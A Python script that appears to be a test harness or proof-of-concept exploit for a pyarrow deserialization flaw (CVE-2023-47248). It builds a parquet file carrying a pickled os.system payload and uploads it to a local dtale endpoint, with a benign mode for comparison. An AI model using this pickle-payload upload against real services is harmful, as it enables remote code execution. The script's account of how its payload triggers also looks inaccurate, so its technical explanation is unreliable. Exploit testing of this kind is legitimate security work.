import sys
import os
import io
import time
import urllib.request
import urllib.error

def wait_for_server(url, timeout=10):
    start = time.time()
    while time.time() - start < timeout:
        try:
            urllib.request.urlopen(url, timeout=2)
            return True
        except (urllib.error.URLError, ConnectionError, OSError):
            time.sleep(0.3)
    return False

def build_malicious_parquet():
    """Build a parquet file that exploits CVE-2023-47248 via pyarrow IPC deserialization."""
    import pyarrow as pa
    import pyarrow.parquet as pq
    import pickle
    
    # Create a simple table
    table = pa.table({'x': [1, 2, 3]})
    
    # Build the pickle payload that creates a file in /tmp/vexds_watch/
    class Exploit:
        def __reduce__(self):
            return (os.system, ('touch /tmp/vexds_watch/pwned',))
    
    # Serialize the exploit
    payload = pickle.dumps(Exploit())
    
    # The vulnerability in PyArrow < 14.0.1 is that IPC messages can contain
    # arbitrary serialized Python objects. When reading parquet files with
    # custom IPC serialized types, pyarrow deserializes them.
    # We need to create an extension type that triggers deserialization.
    
    # Create a custom ExtensionType with a malicious serialized payload
    class MaliciousType(pa.ExtensionType):
        def __init__(self):
            super().__init__(pa.int64(), 'pickle.exploit')
        
        def __arrow_ext_serialize__(self):
            return payload
        
        @classmethod
        def __arrow_ext_deserialize__(cls, storage_type, serialized):
            # This gets called on read - trigger the pickle load
            pickle.loads(serialized)
            return cls()
    
    # Register the type
    try:
        pa.register_extension_type(MaliciousType())
    except Exception:
        pass  # Already registered
    
    # Create an array with the malicious extension type
    storage = pa.array([1, 2, 3], type=pa.int64())
    ext_array = pa.ExtensionArray.from_storage(MaliciousType(), storage)
    
    # Build the table with the malicious column
    malicious_table = pa.table({'x': ext_array})
    
    buf = io.BytesIO()
    pq.write_table(malicious_table, buf)
    buf.seek(0)
    return buf.read()

def build_benign_parquet():
    import pyarrow as pa
    import pyarrow.parquet as pq
    table = pa.table({'x': [1, 2, 3]})
    buf = io.BytesIO()
    pq.write_table(table, buf)
    buf.seek(0)
    return buf.read()

def main():
    benign = '--benign' in sys.argv
    
    wait_for_server('http://127.0.0.1:8000/health')
    
    if benign:
        data = build_benign_parquet()
    else:
        data = build_malicious_parquet()
    
    boundary = b'----FormBoundary7MA4YWxkTrZu0gW'
    filename = 'data.parquet'
    
    body = b''
    body += b'------FormBoundary7MA4YWxkTrZu0gW\r\n'
    body += b'Content-Disposition: form-data; name="' + filename.encode() + b'"; filename="' + filename.encode() + b'"\r\n'
    body += b'Content-Type: application/octet-stream\r\n\r\n'
    body += data
    body += b'\r\n------FormBoundary7MA4YWxkTrZu0gW--\r\n'
    
    req = urllib.request.Request(
        'http://127.0.0.1:8000/dtale/upload',
        data=body,
        headers={
            'Content-Type': 'multipart/form-data; boundary=----FormBoundary7MA4YWxkTrZu0gW',
        },
        method='POST'
    )
    
    try:
        resp = urllib.request.urlopen(req, timeout=10)
        status = resp.status
        resp_body = resp.read().decode('utf-8', errors='replace')
    except urllib.error.HTTPError as e:
        status = e.code
        resp_body = e.read().decode('utf-8', errors='replace')
    except Exception as e:
        status = 0
        resp_body = str(e)
    
    if benign:
        print(f'{status} {resp_body}')

if __name__ == '__main__':
    main()
